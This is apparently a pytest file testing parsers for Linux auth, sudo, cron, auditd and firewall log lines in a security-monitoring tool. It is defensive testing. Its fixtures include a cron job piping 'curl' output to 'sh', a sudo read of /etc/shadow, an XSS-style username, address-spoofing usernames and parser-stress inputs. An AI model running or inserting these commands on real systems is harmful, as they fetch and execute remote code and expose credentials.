"""Log-source parsers: every fixture line parses (or is explicitly unknown), with the right fields."""  # noqa: E501

import time
from pathlib import Path

import pytest

from app.ingest.parsers import parse_event
from app.ingest.parsers.base import ParseResult, kv_pairs
from app.ingest.replay import fixture_lines
from app.ingest.syslog import parse_syslog
from tests.pki import REPO_ROOT

FIXTURES = REPO_ROOT / "fixtures" / "linux"
FILES = sorted(FIXTURES.glob("*/*.log"))
# Lines we deliberately don't parse (yet). Each must be listed with a reason.
EXPECTED_UNKNOWN_FILE = FIXTURES / "expected-unknown.txt"


def _expected_unknown() -> set[str]:
    if not EXPECTED_UNKNOWN_FILE.exists():
        return set()
    out = set()
    for line in EXPECTED_UNKNOWN_FILE.read_text(encoding="utf-8").splitlines():
        if line and not line.startswith("#"):
            out.add(line.split("\t", 1)[0])
    return out


def ev(line: str) -> ParseResult:
    return parse_event(parse_syslog(line))


def msg(program: str, text: str, pid: str = "100") -> ParseResult:
    return ev(f"<38>1 2026-11-29T10:00:00Z web1 {program} {pid} - -  {text}")


@pytest.mark.parametrize("path", FILES, ids=lambda p: f"{p.parent.name}/{p.name}")
def test_every_fixture_line_is_parsed_or_expected_unknown(path: Path) -> None:
    allowed = _expected_unknown()
    problems = []
    for line in fixture_lines([path]):
        r = ev(line)
        assert r.status != "error", line
        if r.status == "unknown" and parse_syslog(line).message.strip() not in allowed:
            problems.append(line)
    assert problems == [], "\n".join(problems)


def test_sshd_failed_and_invalid() -> None:
    r = msg("sshd", "Failed password for invalid user admin from 203.0.113.11 port 50022 ssh2")
    assert (r.parser, r.action) == ("sshd", "login_failed")
    assert r.fields == {
        "method": "password",
        "user": "admin",
        "invalid_user": True,
        "src_ip": "203.0.113.11",
        "src_port": 50022,
    }
    r = msg("sshd-session", "Failed password for root from 203.0.113.11 port 1 ssh2")
    assert r.fields["user"] == "root" and r.fields["invalid_user"] is False
    r = msg("sshd", "Invalid user oracle from 203.0.113.11 port 2")
    assert (r.action, r.fields["user"]) == ("invalid_user", "oracle")


@pytest.mark.parametrize(
    ("text", "user", "src"),
    [
        # Found by the stress test: spaces or markup in a username made the line
        # unparseable, so brute force with such names was invisible to R01/R02.
        ("Failed password for invalid user a b from 198.51.100.22 port 4 ssh2", "a b",
         "198.51.100.22"),
        ("Failed password for invalid user <img src=x onerror=alert(1)> from 198.51.100.21 "
         "port 5 ssh2", "<img src=x onerror=alert(1)>", "198.51.100.21"),
        # A username that fakes an address must not change the source address.
        ("Failed password for invalid user x from 10.0.0.1 port 22 from 198.51.100.9 port 4 ssh2",
         "x from 10.0.0.1 port 22", "198.51.100.9"),
        ("Failed password for invalid user y from 10.0.0.1 port 22 ssh2: A B from 198.51.100.9 "
         "port 4 ssh2", "y from 10.0.0.1 port 22 ssh2: A B", "198.51.100.9"),
        ("Failed publickey for git from 198.51.100.7 port 9 ssh2: ED25519 SHA256:abc", "git",
         "198.51.100.7"),
        ("Invalid user a b c from 198.51.100.8 port 7", "a b c", "198.51.100.8"),
        ("maximum authentication attempts exceeded for invalid user p q from 198.51.100.6 port 3 "
         "ssh2 [preauth]", "p q", "198.51.100.6"),
        ("Failed password for " + "A" * 500 + " from 198.51.100.5 port 2 ssh2", "A" * 64,
         "198.51.100.5"),
    ],
)  # fmt: skip
def test_sshd_hostile_usernames_keep_the_real_source(text: str, user: str, src: str) -> None:
    r = msg("sshd", text)
    assert r.parser == "sshd" and r.fields["user"] == user and r.fields["src_ip"] == src


def test_heartbeat_reports_lines_journald_dropped() -> None:
    r = msg("bastion-heartbeat", "alive")
    assert (r.parser, r.action) == ("heartbeat", "heartbeat") and "syslog_missed" not in r.fields
    r = msg("bastion-heartbeat", "alive syslog_missed=0 window_min=15")
    assert r.action == "heartbeat" and r.fields["syslog_missed"] == 0
    r = msg("bastion-heartbeat", "alive syslog_missed=3318 window_min=15")
    assert r.action == "lines_lost" and r.fields["syslog_missed"] == 3318
    assert r.fields["window_min"] == 15
    r = msg("bastion-heartbeat", "alive syslog_missed=99999999999")  # too long: ignored
    assert r.action == "heartbeat"


def test_sshd_accepted_publickey_fingerprint() -> None:
    r = msg(
        "sshd",
        "Accepted publickey for alice from 203.0.113.11 port 3 ssh2: ED25519 SHA256:abcDEF123+/x",
    )
    assert r.action == "login_success"
    assert r.fields["method"] == "publickey"
    assert r.fields["key_type"] == "ED25519"
    assert r.fields["key_fingerprint"] == "SHA256:abcDEF123+/x"


def test_sshd_connection_closed_preauth() -> None:
    r = msg("sshd", "Connection closed by authenticating user root 203.0.113.11 port 4 [preauth]")
    assert r.action == "connection_closed"
    assert r.fields == {"user": "root", "src_ip": "203.0.113.11", "src_port": 4, "preauth": True}


def test_pam_auth_failure_and_session() -> None:
    r = msg(
        "sshd",
        "pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh "
        "ruser= rhost=203.0.113.11  user=root",
    )
    assert (r.parser, r.action) == ("pam", "auth_failure")
    assert r.fields["rhost"] == "203.0.113.11" and r.fields["user"] == "root"
    assert "ruser" not in r.fields  # empty values are dropped
    r = msg("su", "pam_unix(su:session): session opened for user alice(uid=1000) by (uid=0)")
    assert r.action == "session_opened"
    assert r.fields["user"] == "alice" and r.fields["uid"] == 1000 and r.fields["by_uid"] == 0


def test_sudo_variants() -> None:
    r = msg(
        "sudo", "   alice : PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow", "-"
    )
    assert r.action == "command"
    assert r.fields["command"] == "/usr/bin/cat /etc/shadow"
    assert r.fields["run_as"] == "root" and r.fields["cwd"] == "/home/alice"
    r = msg(
        "sudo",
        "alice : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh",
        "-",
    )
    assert r.action == "auth_failed" and r.fields["attempts"] == 3 and r.fields["tty"] == "pts/0"
    r = msg("sudo", "bob : user NOT in sudoers ; PWD=/ ; USER=root ; COMMAND=/usr/bin/id", "-")
    assert r.action == "not_in_sudoers" and r.fields["user"] == "bob"
    # A command containing ' ; ' stays whole
    r = msg("sudo", "alice : PWD=/ ; USER=root ; COMMAND=/bin/sh -c id ; whoami", "-")
    assert r.fields["command"] == "/bin/sh -c id ; whoami"


def test_su() -> None:
    assert msg("su", "FAILED SU (to alice) bob on pts/0").fields == {
        "target": "alice",
        "user": "bob",
        "tty": "pts/0",
    }
    assert msg("su", "(to root) alice on pts/1").action == "su_success"


def test_accounts() -> None:
    r = msg(
        "useradd",
        "new user: name=mallory, UID=0, GID=0, home=/root2, shell=/bin/bash, from=/dev/pts/0",
    )
    assert r.action == "user_created" and r.fields["uid"] == 0 and r.fields["user"] == "mallory"
    r = msg("usermod", "add 'alice' to group 'sudo'")
    assert r.action == "group_member_added" and r.fields == {
        "user": "alice",
        "group": "sudo",
        "shadow": False,
    }
    assert msg("gpasswd", "user bob added by root to group deploy").fields["by_user"] == "root"
    assert msg("userdel", "delete user 'mallory'").action == "user_deleted"
    r = msg("usermod", "change user 'bob' shell from '/bin/sh' to '/bin/bash'")
    assert r.fields["attribute"] == "shell" and r.fields["new_value"] == "/bin/bash"


def test_cron() -> None:
    r = msg("CRON", "(root) CMD (curl -s http://203.0.113.80/x | sh)")
    assert r.action == "job_run" and r.fields["command"] == "curl -s http://203.0.113.80/x | sh"
    assert msg("crontab", "(root) REPLACE (alice)").fields == {"by_user": "root", "user": "alice"}


def test_systemd() -> None:
    r = msg("systemd", "Started dbus-update.service - System Update Helper.", "1")
    assert r.action == "unit_started" and r.fields["unit"] == "dbus-update.service"
    r = msg("systemd", "ssh.service: Failed with result 'signal'.", "1")
    assert r.action == "unit_failed" and r.fields["unit"] == "ssh.service"
    r = msg("systemd", "Reloading requested from client PID 2210 ('systemctl') (unit x)...", "1")
    assert r.action == "daemon_reload_requested" and r.fields["client"] == "systemctl"


def test_apt_and_dpkg() -> None:
    r = msg("apt-history", "Install: nano:arm64 (7.2-1+deb12u1), libx:arm64 (1.0, automatic)", "-")
    assert r.action == "package_install"
    assert r.fields["packages"] == ["nano:arm64 7.2-1+deb12u1", "libx:arm64 1.0"]
    r = msg("apt-history", "Commandline: apt-get install -y nmap", "-")
    assert r.action == "command_line" and r.fields["value"] == "apt-get install -y nmap"
    r = msg("dpkg", "2026-11-29 15:08:17 install nano:arm64 <none> 7.2-1", "-")
    assert r.action == "dpkg_install" and r.fields["package"] == "nano:arm64"


def test_firewall() -> None:
    r = msg(
        "kernel",
        "[UFW BLOCK] IN=eth0 OUT= MAC=02:00 SRC=203.0.113.50 DST=192.0.2.10 LEN=60 "
        "PROTO=TCP SPT=51234 DPT=23 WINDOW=64240 RES=0x00 SYN URGP=0",
        "-",
    )
    assert r.action == "packet_logged"
    f = r.fields
    assert (f["source"], f["verdict"], f["src_ip"], f["dst_port"]) == (
        "ufw",
        "block",
        "203.0.113.50",
        23,
    )
    assert f["tcp_flags"] == ["SYN"] and "out_iface" not in f


def test_auditd_execve_hex_args() -> None:
    r = msg(
        "audisp-syslog",
        'type=EXECVE msg=audit(1795950005.000:2002): argc=3 a0="bash" a1="-c" a2=69642026262077686F616D69',  # noqa: E501
    )
    assert r.action == "audit_execve"
    assert r.fields["args"] == ["bash", "-c", "id && whoami"]
    assert r.fields["audit_serial"] == "2002"
    r = msg(
        "audisp-syslog",
        "type=SYSCALL msg=audit(1.0:7): arch=c000003e syscall=59 success=yes auid=1001 uid=0 "
        'comm="bash" exe="/usr/bin/bash" key="bastion_exec_root"',
    )
    assert r.fields["key"] == "bastion_exec_root" and r.fields["exe"] == "/usr/bin/bash"


def test_unknown_program_and_unrecognised_line() -> None:
    assert msg("nginx", "GET / 200").status == "unknown"
    r = msg("sshd", "something sshd says that we do not know")
    assert (r.status, r.parser) == ("unknown", "sshd")


def test_parser_bug_becomes_error_not_exception(monkeypatch: pytest.MonkeyPatch) -> None:
    import app.ingest.parsers as registry

    def broken(_: str) -> ParseResult:
        raise RuntimeError("bug")

    monkeypatch.setitem(registry.PARSERS, "sshd", broken)
    assert msg("sshd", "Accepted password for x from 1.2.3.4 port 1").status == "error"
    assert msg("sudo", "alice : PWD=/ ; USER=root ; COMMAND=/bin/true", "-").status == "parsed"


def test_kv_pairs() -> None:
    kv, flags = kv_pairs('a=1 b="x y" c=\'q\' FLAG d= e="unterminated')
    assert kv == {"a": "1", "b": "x y", "c": "q", "d": "", "e": "unterminated"}
    assert flags == ["FLAG"]


@pytest.mark.parametrize(
    ("program", "text"),
    [
        ("sshd", "Failed " + "x" * 50_000),
        ("sshd", "Connection closed by " + "invalid user " * 5000),
        ("sudo", "a : " + " ; " * 20_000 + "COMMAND=x"),
        ("kernel", "IN= SRC=" + 'a="' * 20_000),
        ("audisp-syslog", "type=EXECVE msg=audit(1.0:1): argc=999999 " + "a0=" * 10_000),
        ("useradd", "new user: " + "name=x, " * 5_000),
        ("systemd", "Started " + "a" * 100_000),
        ("CRON", "(root) CMD (" + "(" * 50_000),
    ],
)
def test_parsers_are_fast_on_hostile_input(program: str, text: str) -> None:
    start = time.perf_counter()
    r = msg(program, text)
    assert time.perf_counter() - start < 0.5
    assert r.status in {"parsed", "unknown"}
